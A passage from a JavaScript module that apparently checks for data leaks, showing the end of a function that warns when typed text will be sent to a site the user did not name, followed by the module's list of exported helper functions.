      : clip((text ? '"' + text + '" will be sent to a site you did not name.' : 'This sends what is in the box to a site you did not name.'), 200),
    firm: false,
    leak: hit ? hit.why : 'site',
  };
}

module.exports = { leakCard, judge, strange, reworded, onPicture, words, saidWords, identifiers, memoryValues, carried, siteNamed, namedIn, titleNamed, hostOf, registrable, subdomain, titleSite, addressFor, tidyAddress, BROWSER_PROCESS, normKeys };
